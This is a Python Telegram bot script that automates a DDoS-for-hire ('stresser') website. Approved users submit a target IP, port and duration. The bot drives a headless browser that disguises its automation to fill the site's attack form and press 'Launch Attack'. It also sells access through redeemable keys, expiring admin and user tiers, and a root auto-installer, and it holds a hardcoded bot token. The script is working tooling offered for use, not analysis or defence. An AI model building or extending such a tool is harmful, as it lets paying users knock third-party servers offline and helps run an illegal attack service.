#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════╗
║     🚀 ULTIMATE TELEGRAM BOT - SINGLE FILE SOLUTION        ║
║     ✅ Auto-Install | ✅ Ubuntu VPS | ✅ All Features      ║
║     🎯 Just Run: python3 ok.py                            ║
╚══════════════════════════════════════════════════════════════╝
"""

import os
import sys
import subprocess
import time

# ============================================================
# 🚀 STEP 1: AUTO-INSTALL ALL DEPENDENCIES
# ============================================================

def auto_install_all():
    """Auto-install everything needed for Ubuntu VPS"""
    print("\n" + "="*60)
    print("🤖 TELEGRAM BOT - AUTO INSTALLER")
    print("="*60 + "\n")
    
    # Check if running as root
    if os.geteuid() != 0:
        print("⚠️  Some commands need sudo. Please run with: sudo python3 ok.py")
        print("🔄 Restarting with sudo...\n")
        os.execvp("sudo", ["sudo", sys.executable] + sys.argv)
    
    # Step 1: Update system
    print("📦 Step 1/6: Updating system packages...")
    subprocess.run(["apt-get", "update", "-y"], check=False)
    print("✅ System updated!\n")
    
    # Step 2: Install system dependencies
    print("📦 Step 2/6: Installing system dependencies...")
    deps = [
        "python3-pip",
        "python3-venv",
        "python3-dev",
        "fonts-liberation",
        "libappindicator3-1",
        "libasound2",
        "libatk-bridge2.0-0",
        "libatk1.0-0",
        "libcups2",
        "libdbus-1-3",
        "libgbm1",
        "libgtk-3-0",
        "libnspr4",
        "libnss3",
        "libx11-xcb1",
        "libxcomposite1",
        "libxdamage1",
        "libxrandr2",
        "xdg-utils",
        "wget",
        "curl",
        "git"
    ]
    for dep in deps:
        subprocess.run(["apt-get", "install", "-y", dep], check=False, capture_output=True)
    print("✅ System dependencies installed!\n")
    
    # Step 3: Upgrade pip
    print("📦 Step 3/6: Upgrading pip...")
    subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "pip"], check=False)
    print("✅ Pip upgraded!\n")
    
    # Step 4: Install Python packages
    print("📦 Step 4/6: Installing Python packages...")
    packages = ["playwright", "python-telegram-bot", "aiohttp", "requests"]
    for pkg in packages:
        subprocess.run([sys.executable, "-m", "pip", "install", pkg], check=False)
    print("✅ Python packages installed!\n")
    
    # Step 5: Install Playwright browsers
    print("📦 Step 5/6: Installing Playwright browsers (Chromium)...")
    subprocess.run([sys.executable, "-m", "playwright", "install", "chromium"], check=False)
    subprocess.run([sys.executable, "-m", "playwright", "install-deps"], check=False)
    print("✅ Playwright browsers installed!\n")
    
    # Step 6: Create necessary directories
    print("📦 Step 6/6: Creating directories...")
    os.makedirs("/tmp/playwright-profile", exist_ok=True)
    print("✅ Directories created!\n")
    
    print("="*60)
    print("🎉 ALL DEPENDENCIES INSTALLED SUCCESSFULLY!")
    print("🔄 Starting bot now...\n")
    print("="*60 + "\n")
    time.sleep(2)

# Run auto-install
auto_install_all()

# ============================================================
# 📦 STEP 2: IMPORT ALL MODULES
# ============================================================

import asyncio
import logging
import json
import string
import random
import re
from datetime import datetime, timedelta
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, filters, ContextTypes
from playwright.async_api import async_playwright

# ============================================================
# ⚙️ STEP 3: CONFIGURATION
# ============================================================

BOT_TOKEN = "8857682534:AAHhle61GSGJqF-63n0XB09mGbKuqkxsa2A"
OWNER_ID = 6793886787

# File paths
DATA_JSON = "users_data.json"
DATA_TXT = "users_data.txt"

# Configure logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ============================================================
# 💾 STEP 4: DATA MANAGEMENT
# ============================================================

data = {
    "approved_users": {},
    "admins": {},
    "keys": {},
    "disapproved_users": []
}

def load_data():
    global data
    try:
        if os.path.exists(DATA_JSON):
            with open(DATA_JSON, 'r') as f:
                data = json.load(f)
            logger.info("✅ Data loaded from JSON")
    except Exception as e:
        logger.error(f"Error loading data: {e}")

def save_data():
    try:
        with open(DATA_JSON, 'w') as f:
            json.dump(data, f, indent=4)
        
        # Human-readable format
        with open(DATA_TXT, 'w') as f:
            f.write("="*60 + "\n")
            f.write(f"📊 USER DATA - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("="*60 + "\n\n")
            
            f.write("✅ APPROVED USERS:\n")
            f.write("-"*40 + "\n")
            for uid, info in data.get("approved_users", {}).items():
                f.write(f"👤 {uid} | Expires: {info.get('expiry')} | By: {info.get('approved_by')}\n")
            
            f.write("\n👮 ADMINS:\n")
            f.write("-"*40 + "\n")
            for uid, info in data.get("admins", {}).items():
                f.write(f"👤 {uid} | Expires: {info.get('expiry')} | By: {info.get('added_by')}\n")
            
            f.write("\n🎟️ KEYS:\n")
            f.write("-"*40 + "\n")
            for key, info in data.get("keys", {}).items():
                f.write(f"🔑 {key} | {info.get('days')} days | Redeemed: {info.get('redeemed')}\n")
        
        logger.info("✅ Data saved")
    except Exception as e:
        logger.error(f"Error saving data: {e}")

def get_time_left(expiry_str):
    try:
        expiry = datetime.strptime(expiry_str, "%Y-%m-%d")
        delta = expiry - datetime.now()
        if delta.days < 0:
            return "⚠️ Expired"
        return f"✅ {delta.days} days"
    except:
        return "N/A"

def generate_random_key():
    return ''.join(random.choices(string.ascii_letters + string.digits, k=20))

def is_owner(user_id):
    return user_id == OWNER_ID

def is_admin(user_id):
    if user_id == OWNER_ID:
        return True
    if str(user_id) in data.get("admins", {}):
        expiry = data["admins"][str(user_id)].get("expiry")
        try:
            if datetime.now() < datetime.strptime(expiry, "%Y-%m-%d"):
                return True
            else:
                del data["admins"][str(user_id)]
                save_data()
        except:
            pass
    return False

def is_approved(user_id):
    if is_admin(user_id):
        return True
    if str(user_id) in data.get("approved_users", {}):
        expiry = data["approved_users"][str(user_id)].get("expiry")
        try:
            if datetime.now() < datetime.strptime(expiry, "%Y-%m-%d"):
                return True
            else:
                del data["approved_users"][str(user_id)]
                save_data()
        except:
            pass
    return False

# ============================================================
# 🌐 STEP 5: BROWSER MANAGEMENT (UBUNTU OPTIMIZED)
# ============================================================

playwright = None
context = None
page = None
logged_in = False
user_state = {}

async def initialize_browser():
    global playwright, context, page
    try:
        if page:
            return True
        
        logger.info("🔄 Initializing browser on Ubuntu VPS...")
        playwright = await async_playwright().start()
        
        context = await playwright.chromium.launch_persistent_context(
            "/tmp/playwright-profile",
            headless=True,
            timeout=60000,
            args=[
                "--no-sandbox",
                "--disable-setuid-sandbox",
                "--disable-dev-shm-usage",
                "--disable-gpu",
                "--disable-blink-features=AutomationControlled",
                "--window-size=1920,1080"
            ],
            ignore_default_args=["--enable-automation"],
            bypass_csp=True
        )
        
        if len(context.pages) > 0:
            page = context.pages[0]
        else:
            page = await context.new_page()
        
        await page.add_init_script("""
            Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
            Object.defineProperty(navigator, 'plugins', { get: () => [1, 2, 3, 4, 5] });
        """)
        
        logger.info("✅ Browser initialized successfully!")
        return True
        
    except Exception as e:
        logger.error(f"Browser initialization error: {e}")
        try:
            if context:
                await context.close()
            if playwright:
                await playwright.stop()
        except:
            pass
        context = None
        page = None
        playwright = None
        return False

async def close_browser():
    global playwright, context, page, logged_in
    try:
        if context:
            await context.close()
        if playwright:
            await playwright.stop()
        page = None
        context = None
        playwright = None
        logged_in = False
        logger.info("✅ Browser closed")
    except Exception as e:
        logger.error(f"Error closing browser: {e}")

# ============================================================
# ⌨️ STEP 6: KEYBOARD BUILDERS
# ============================================================

def get_owner_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔓 Login", callback_data="login"),
         InlineKeyboardButton("📊 Check Status", callback_data="check")],
        [InlineKeyboardButton("✅ Approve User", callback_data="approve"),
         InlineKeyboardButton("❌ Disapprove User", callback_data="disapprove")],
        [InlineKeyboardButton("👮 Add Admin", callback_data="add_admin"),
         InlineKeyboardButton("🚫 Remove Admin", callback_data="remove_admin")],
        [InlineKeyboardButton("🎟️ Generate Key", callback_data="gen_key"),
         InlineKeyboardButton("🚀 Run Attack", callback_data="run")],
        [InlineKeyboardButton("📊 View Stats", callback_data="stats"),
         InlineKeyboardButton("🔴 Logout", callback_data="logout")]
    ])

def get_admin_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("✅ Approve User", callback_data="approve"),
         InlineKeyboardButton("❌ Disapprove User", callback_data="disapprove")],
        [InlineKeyboardButton("👮 Add Admin", callback_data="add_admin"),
         InlineKeyboardButton("🚫 Remove Admin", callback_data="remove_admin")],
        [InlineKeyboardButton("🎟️ Generate Key", callback_data="gen_key"),
         InlineKeyboardButton("🚀 Run Attack", callback_data="run")],
        [InlineKeyboardButton("📊 View Stats", callback_data="stats")]
    ])

def get_approved_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🚀 Run Attack", callback_data="run")],
        [InlineKeyboardButton("📊 My Status", callback_data="my_status")]
    ])

def get_user_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🎟️ Redeem Key", callback_data="redeem_key")]
    ])

# ============================================================
# 🤖 STEP 7: BOT COMMAND HANDLERS
# ============================================================

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user_name = update.effective_user.first_name or "User"
    
    msg = f"👋 **Welcome {user_name}!**\n\n"
    
    if is_owner(user_id):
        msg += "🔑 **You are the Owner**\nFull access granted.\n\n🎮 Choose an option:"
        keyboard = get_owner_keyboard()
    elif is_admin(user_id):
        msg += "👮 **You are an Admin**\nManage users and generate keys.\n\n🎮 Choose an option:"
        keyboard = get_admin_keyboard()
    elif is_approved(user_id):
        msg += "✅ **You are Approved**\nYou can run attacks.\n\n🎮 Choose an option:"
        keyboard = get_approved_keyboard()
    else:
        msg += "📌 **Welcome!**\nRedeem a key to get access.\n\n🎮 Choose an option:"
        keyboard = get_user_keyboard()
    
    await update.message.reply_text(msg, parse_mode='Markdown', reply_markup=keyboard)

# ============================================================
# 🎯 STEP 8: CALLBACK HANDLER
# ============================================================

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = query.from_user.id
    data_callback = query.data
    
    if data_callback == "login":
        if not is_owner(user_id):
            await query.message.reply_text("❌ Only owner can use this!")
            return
        await query.message.reply_text("🚀 Starting login...", parse_mode='Markdown')
        await start_login_flow(query.message, context)
        return
    
    elif data_callback == "check":
        if not is_owner(user_id):
            await query.message.reply_text("❌ Only owner can use this!")
            return
        await check_status(query.message, context)
        return
    
    elif data_callback == "logout":
        if not is_owner(user_id):
            await query.message.reply_text("❌ Only owner can use this!")
            return
        await logout_session(query.message, context)
        return
    
    elif data_callback == "approve":
        if not is_admin(user_id):
            await query.message.reply_text("❌ Only admin/owner can use this!")
            return
        user_state[user_id] = {'action': 'approve', 'step': 'awaiting_id'}
        await query.message.reply_text("✅ **Approve User**\nSend: `<user_id> <days>`\nExample: `123456789 30`", parse_mode='Markdown')
        return
    
    elif data_callback == "disapprove":
        if not is_admin(user_id):
            await query.message.reply_text("❌ Only admin/owner can use this!")
            return
        user_state[user_id] = {'action': 'disapprove', 'step': 'awaiting_id'}
        await query.message.reply_text("❌ **Disapprove User**\nSend user ID: `123456789`", parse_mode='Markdown')
        return
    
    elif data_callback == "add_admin":
        if not is_admin(user_id):
            await query.message.reply_text("❌ Only admin/owner can use this!")
            return
        user_state[user_id] = {'action': 'add_admin', 'step': 'awaiting_id'}
        await query.message.reply_text("👮 **Add Admin**\nSend: `<user_id> <days>`\nExample: `987654321 60`", parse_mode='Markdown')
        return
    
    elif data_callback == "remove_admin":
        if not is_admin(user_id):
            await query.message.reply_text("❌ Only admin/owner can use this!")
            return
        user_state[user_id] = {'action': 'remove_admin', 'step': 'awaiting_id'}
        await query.message.reply_text("🚫 **Remove Admin**\nSend user ID: `987654321`", parse_mode='Markdown')
        return
    
    elif data_callback == "gen_key":
        if not is_admin(user_id):
            await query.message.reply_text("❌ Only admin/owner can use this!")
            return
        user_state[user_id] = {'action': 'gen_key', 'step': 'awaiting_days'}
        await query.message.reply_text("🎟️ **Generate Key**\nSend days: `30`", parse_mode='Markdown')
        return
    
    elif data_callback == "run":
        if not is_approved(user_id):
            await query.message.reply_text("❌ You need approval to use this!")
            return
        user_state[user_id] = {'action': 'run', 'step': 'awaiting_params'}
        await query.message.reply_text("🚀 **Run Attack**\nSend: `<IP> <PORT> <TIME>`\nExample: `192.168.1.1 80 300`", parse_mode='Markdown')
        return
    
    elif data_callback == "stats":
        await show_stats(query.message, user_id)
        return
    
    elif data_callback == "my_status":
        await show_my_status(query.message, user_id)
        return
    
    elif data_callback == "redeem_key":
        user_state[user_id] = {'action': 'redeem', 'step': 'awaiting_key'}
        await query.message.reply_text("🎟️ **Redeem Key**\nSend your key:", parse_mode='Markdown')
        return

# ============================================================
# 📨 STEP 9: MESSAGE HANDLER
# ============================================================

async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    text = update.message.text
    
    # Login flow
    if user_id == OWNER_ID:
        state = user_state.get(OWNER_ID, {}).get('step')
        if state == 'waiting_token':
            await enter_token(update, context, text)
            return
        elif state == 'waiting_captcha':
            await enter_captcha(update, context, text)
            return
    
    if user_id not in user_state:
        await update.message.reply_text("ℹ️ Use /start to see options.")
        return
    
    action = user_state[user_id].get('action')
    
    if action == 'approve':
        await process_approve(update, context, text)
    elif action == 'disapprove':
        await process_disapprove(update, context, text)
    elif action == 'add_admin':
        await process_add_admin(update, context, text)
    elif action == 'remove_admin':
        await process_remove_admin(update, context, text)
    elif action == 'gen_key':
        await process_gen_key(update, context, text)
    elif action == 'run':
        await process_run(update, context, text)
    elif action == 'redeem':
        await process_redeem(update, context, text)

# ============================================================
# 🔧 STEP 10: PROCESS FUNCTIONS
# ============================================================

async def process_approve(update: Update, context: ContextTypes.DEFAULT_TYPE, text: str):
    user_id = update.effective_user.id
    try:
        parts = text.strip().split()
        if len(parts) != 2:
            await update.message.reply_text("❌ Invalid format! Use: `<user_id> <days>`", parse_mode='Markdown')
            return
        
        target_id, days = parts[0], int(parts[1])
        expiry = (datetime.now() + timedelta(days=days)).strftime("%Y-%m-%d")
        
        data["approved_users"][target_id] = {"expiry": expiry, "approved_by": user_id}
        if int(target_id) in data.get("disapproved_users", []):
            data["disapproved_users"].remove(int(target_id))
        
        save_data()
        await update.message.reply_text(f"✅ **User Approved!**\n👤 ID: `{target_id}`\n📅 {days} days\n⏰ Expires: {expiry}", parse_mode='Markdown')
        user_state.pop(user_id, None)
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def process_disapprove(update: Update, context: ContextTypes.DEFAULT_TYPE, text: str):
    user_id = update.effective_user.id
    try:
        target_id = int(text.strip())
        if str(target_id) in data.get("approved_users", {}):
            del data["approved_users"][str(target_id)]
        if target_id not in data.get("disapproved_users", []):
            data["disapproved_users"].append(target_id)
        save_data()
        await update.message.reply_text(f"❌ **User Disapproved!**\n👤 ID: `{target_id}`", parse_mode='Markdown')
        user_state.pop(user_id, None)
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def process_add_admin(update: Update, context: ContextTypes.DEFAULT_TYPE, text: str):
    user_id = update.effective_user.id
    try:
        parts = text.strip().split()
        if len(parts) != 2:
            await update.message.reply_text("❌ Invalid format! Use: `<user_id> <days>`", parse_mode='Markdown')
            return
        
        target_id, days = parts[0], int(parts[1])
        expiry = (datetime.now() + timedelta(days=days)).strftime("%Y-%m-%d")
        
        data["admins"][target_id] = {"expiry": expiry, "added_by": user_id}
        save_data()
        await update.message.reply_text(f"👮 **Admin Added!**\n👤 ID: `{target_id}`\n📅 {days} days", parse_mode='Markdown')
        user_state.pop(user_id, None)
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def process_remove_admin(update: Update, context: ContextTypes.DEFAULT_TYPE, text: str):
    user_id = update.effective_user.id
    try:
        target_id = text.strip()
        if target_id in data.get("admins", {}):
            del data["admins"][target_id]
            save_data()
            await update.message.reply_text(f"🚫 **Admin Removed!**\n👤 ID: `{target_id}`", parse_mode='Markdown')
        else:
            await update.message.reply_text(f"❌ User `{target_id}` is not an admin.", parse_mode='Markdown')
        user_state.pop(user_id, None)
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def process_gen_key(update: Update, context: ContextTypes.DEFAULT_TYPE, text: str):
    user_id = update.effective_user.id
    try:
        days = int(text.strip())
        key = generate_random_key()
        data["keys"][key] = {"days": days, "created_by": user_id, "redeemed": False, "redeemed_by": None}
        save_data()
        await update.message.reply_text(f"🎟️ **Key Generated!**\n🔑 `{key}`\n📅 {days} days", parse_mode='Markdown')
        user_state.pop(user_id, None)
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def process_run(update: Update, context: ContextTypes.DEFAULT_TYPE, text: str):
    global page, logged_in
    user_id = update.effective_user.id
    
    if not logged_in or not page:
        await update.message.reply_text("❌ **Not logged in!** Please login first.", parse_mode='Markdown')
        return
    
    try:
        parts = text.strip().split()
        if len(parts) != 3:
            await update.message.reply_text("❌ Invalid! Use: `<IP> <PORT> <TIME>`", parse_mode='Markdown')
            return
        
        ip, port, duration = parts
        await update.message.reply_text(f"⚡ **Preparing attack...**\n🎯 {ip}:{port}\n⏱️ {duration}s", parse_mode='Markdown')
        
        await page.goto("https://satellitestress.st/attack", wait_until="load", timeout=60000)
        await asyncio.sleep(2 + random.uniform(1, 2))
        
        await page.fill("input[placeholder='104.29.138.132']", ip)
        await asyncio.sleep(0.5)
        await page.fill("input[placeholder='80']", port)
        await asyncio.sleep(0.5)
        await page.fill("input[placeholder='60']", duration)
        await asyncio.sleep(0.5)
        
        await page.click("button:has-text('Launch Attack')")
        await asyncio.sleep(2)
        
        await update.message.reply_text(f"🚀 **Attack Started!**\n🎯 {ip}:{port}\n⏱️ {duration}s", parse_mode='Markdown')
        user_state.pop(user_id, None)
        
    except Exception as e:
        await update.message.reply_text(f"❌ **Attack Failed:** {str(e)}")

async def process_redeem(update: Update, context: ContextTypes.DEFAULT_TYPE, text: str):
    user_id = update.effective_user.id
    try:
        key = text.strip()
        if key not in data.get("keys", {}):
            await update.message.reply_text("❌ **Invalid key!**")
            user_state.pop(user_id, None)
            return
        
        key_data = data["keys"][key]
        if key_data.get("redeemed"):
            await update.message.reply_text("❌ **Key already redeemed!**")
            user_state.pop(user_id, None)
            return
        
        days = key_data.get("days", 0)
        expiry = (datetime.now() + timedelta(days=days)).strftime("%Y-%m-%d")
        
        data["approved_users"][str(user_id)] = {"expiry": expiry, "approved_by": "key_redemption"}
        data["keys"][key]["redeemed"] = True
        data["keys"][key]["redeemed_by"] = user_id
        save_data()
        
        await update.message.reply_text(f"🎉 **Key Redeemed!**\n✅ Access granted for {days} days\n⏰ Expires: {expiry}", parse_mode='Markdown')
        user_state.pop(user_id, None)
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

# ============================================================
# 🔐 STEP 11: LOGIN FLOW
# ============================================================

async def start_login_flow(message, context: ContextTypes.DEFAULT_TYPE):
    global page, logged_in
    try:
        if not page:
            await initialize_browser()
        
        await page.goto("https://satellitestress.st/login", wait_until="load", timeout=60000)
        await asyncio.sleep(3)
        
        if "dashboard" in page.url or "attack" in page.url:
            logged_in = True
            await message.reply_text("✅ **Already logged in!**", parse_mode='Markdown')
            return
        
        await page.screenshot(path="login_screen.png")
        with open("login_screen.png", 'rb') as photo:
            await message.reply_photo(photo=photo, caption="📸 **Login Page**\nSend Access Token:")
        os.remove("login_screen.png")
        
        user_state[OWNER_ID] = {'step': 'waiting_token'}
    except Exception as e:
        await message.reply_text(f"❌ **Login Error:** {str(e)}")

async def enter_token(update: Update, context: ContextTypes.DEFAULT_TYPE, token: str):
    global page
    try:
        await page.fill("#token", token)
        await asyncio.sleep(1)
        
        user_state[OWNER_ID] = {'step': 'waiting_captcha'}
        await page.screenshot(path="captcha_view.png")
        with open("captcha_view.png", "rb") as photo:
            await update.message.reply_photo(photo=photo, caption="✅ **Token Entered!**\nSend Captcha:")
        os.remove("captcha_view.png")
    except Exception as e:
        await update.message.reply_text(f"❌ **Token Error:** {str(e)}")

async def enter_captcha(update: Update, context: ContextTypes.DEFAULT_TYPE, captcha: str):
    global page, logged_in
    try:
        await page.fill("input[aria-label='Enter captcha answer']", captcha)
        await asyncio.sleep(1)
        await page.click("button[type='submit']")
        await asyncio.sleep(4)
        
        if "dashboard" in page.url or "attack" in page.url:
            logged_in = True
            await update.message.reply_text("✅ **Login Success!** 🎉\n🚀 Ready for attacks!", parse_mode='Markdown')
        else:
            await page.screenshot(path="fail.png")
            with open("fail.png", "rb") as f:
                await update.message.reply_photo(f, caption="❌ **Login failed!** Retry.")
            os.remove("fail.png")
    except Exception as e:
        await update.message.reply_text(f"❌ **Login Error:** {str(e)}")
    finally:
        user_state.pop(OWNER_ID, None)

# ============================================================
# 📊 STEP 12: STATUS FUNCTIONS
# ============================================================

async def check_status(message, context: ContextTypes.DEFAULT_TYPE):
    global page, logged_in
    if not page:
        await message.reply_text("❌ Browser not initialized!", parse_mode='Markdown')
        return
    
    try:
        if "dashboard" in page.url or "attack" in page.url:
            logged_in = True
            await message.reply_text("✅ **Status: LOGGED IN** 🟢", parse_mode='Markdown')
        else:
            logged_in = False
            await message.reply_text("❌ **Status: NOT LOGGED IN** 🔴", parse_mode='Markdown')
    except:
        logged_in = False
        await message.reply_text("❌ **Status: ERROR** ⚠️", parse_mode='Markdown')

async def show_stats(message, user_id):
    stats = f"""📊 **System Statistics**

✅ Approved Users: {len(data.get('approved_users', {}))}
👮 Admins: {len(data.get('admins', {}))}
🎟️ Total Keys: {len(data.get('keys', {}))}
✔ Redeemed Keys: {sum(1 for k in data.get('keys', {}).values() if k.get('redeemed'))}
❌ Disapproved: {len(data.get('disapproved_users', []))}

🔄 Updated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"""
    await message.reply_text(stats, parse_mode='Markdown')

async def show_my_status(message, user_id):
    if is_owner(user_id):
        status = "🔑 Owner - Unlimited Access"
    elif str(user_id) in data.get("admins", {}):
        expiry = data["admins"][str(user_id)].get("expiry")
        status = f"👮 Admin - Expires: {expiry}\n⏳ {get_time_left(expiry)}"
    elif str(user_id) in data.get("approved_users", {}):
        expiry = data["approved_users"][str(user_id)].get("expiry")
        status = f"✅ Approved - Expires: {expiry}\n⏳ {get_time_left(expiry)}"
    else:
        status = "❌ No Access - Redeem a key!"
    
    await message.reply_text(f"👤 **Your Status**\n\n{status}", parse_mode='Markdown')

async def logout_session(message, context: ContextTypes.DEFAULT_TYPE):
    await close_browser()
    await message.reply_text("✅ **Browser closed!** 🔴", parse_mode='Markdown')

# ============================================================
# 🚀 STEP 13: MAIN FUNCTION
# ============================================================

def main():
    print("\n" + "="*60)
    print("🤖 TELEGRAM BOT STARTING...")
    print("="*60)
    print(f"📁 Data file: {DATA_JSON}")
    print(f"👤 Owner ID: {OWNER_ID}")
    print(f"🔑 Bot Token: {BOT_TOKEN[:10]}...")
    print("="*60 + "\n")
    
    load_data()
    
    app = Application.builder().token(BOT_TOKEN).build()
    
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CallbackQueryHandler(button_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    
    print("✅ Bot is running! Press Ctrl+C to stop.\n")
    logger.info("Bot started successfully!")
    
    app.run_polling()

if __name__ == '__main__':
    main()